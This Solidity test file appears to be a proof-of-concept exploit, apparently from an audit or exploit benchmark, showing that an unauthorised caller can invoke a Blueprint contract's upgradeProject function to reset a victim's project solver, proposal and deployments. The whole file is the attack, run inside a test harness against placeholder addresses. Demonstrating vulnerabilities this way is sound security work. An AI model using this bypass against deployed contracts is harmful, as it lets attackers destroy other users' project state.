// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_538_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xB0B);
        address attacker = address(0xBEEF);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = bytes32("victim-project-1");
        _createVictimProject(victim, pid);
        _assertBefore(pid);

        bytes memory data = abi.encodeWithSelector(blueprint.upgradeProject.selector, pid);
        bool ok = _bypass("unauthUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        _assertAfter(pid);
    }

    function _createVictimProject(address victim, bytes32 pid) private {
        vm.prank(victim);
        blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "https://server");
    }

    function _assertBefore(bytes32 pid) private {
        (, , bytes32[] memory deps) = blueprint.getProjectInfo(pid);
        assertEq(deps.length, 1, "victim deployment missing");
    }

    function _assertAfter(bytes32 pid) private {
        (address solver, bytes32 prop, bytes32[] memory deps) = blueprint.getProjectInfo(pid);
        assertEq(solver, address(0), "solver not reset");
        assertEq(prop, bytes32(0), "proposal not reset");
        assertEq(deps.length, 0, "deployment not reset");
    }
}
